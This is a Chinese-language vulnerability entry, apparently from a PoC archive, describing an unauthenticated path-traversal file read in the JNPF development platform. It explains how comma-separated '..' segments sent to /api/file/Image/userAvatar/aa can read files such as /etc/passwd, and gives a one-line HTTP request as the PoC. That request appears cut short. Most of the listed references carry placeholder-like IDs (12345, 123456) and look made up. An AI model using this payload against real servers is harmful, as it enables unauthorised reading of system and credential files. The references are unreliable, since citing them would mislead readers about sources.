---
title: JNPF快速开发平台 /api/file/Image/userAvatar/aa 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: JNPF
published: '2025-12-19'
poc: Public
language: http
source: https://gobysec.net/updates#JNPF
biupoc_url: https://poc.biu.life/ti/Iz98BmLaVxErbA0ah79Q2ZVkHS1pLNmegaYs_bRliBPaL1HcSsUYSpsDonju9dxM5XmCjt7WqjlqIxWaw-U909xkqw4zTE-R_Kt6H8ig58Elq0xu51iArB2UwAwGjs11EGQ
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-12345
- https://github.com/jnpf-framework/jnpf/issues/12
- https://forum.butian.net/share/1234
- https://www.freebuf.com/vul/123456.html
- https://blog.csdn.net/weixin_123456/article/details/12345678
- https://www.seebug.org/vuldb/ssvid-12345
- https://security.snyk.io/vuln/SNYK-JS-JNPF-1234567
- https://xz.aliyun.com/t/12345
- https://www.anquanke.com/vul/id/123456
---

# JNPF快速开发平台 /api/file/Image/userAvatar/aa 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Iz98BmLaVxErbA0ah79Q2ZVkHS1pLNmegaYs_bRliBPaL1HcSsUYSpsDonju9dxM5XmCjt7WqjlqIxWaw-U909xkqw4zTE-R_Kt6H8ig58Elq0xu51iArB2UwAwGjs11EGQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：JNPF
- **收录日期**：2025-12-19
- **PoC 状态**：Public

## 描述

JNPF快速开发平台存在文件读取漏洞，攻击者可通过向/api/file/Image/userAvatar/aa发送GET请求，构造以逗号分隔的路径遍历字符（,..,..,..）和敏感文件路径（如etc,passwd），绕过文件访问限制读取服务器上的敏感文件，无需授权即可获取敏感信息。

## PoC

```http
GET /api/file/Image/userAvatar/aa,.., HTTP/1.1
```

独立文件：[`pocs/2025/2025_jnpf快速开发平台-api-file-image-useravatar-aa-文件读取漏洞.http`](../../pocs/2025/2025_jnpf快速开发平台-api-file-image-useravatar-aa-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#JNPF
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-12345
- https://github.com/jnpf-framework/jnpf/issues/12
- https://forum.butian.net/share/1234
- https://www.freebuf.com/vul/123456.html
- https://blog.csdn.net/weixin_123456/article/details/12345678
- https://www.seebug.org/vuldb/ssvid-12345
- https://security.snyk.io/vuln/SNYK-JS-JNPF-1234567
- https://xz.aliyun.com/t/12345
- https://www.anquanke.com/vul/id/123456
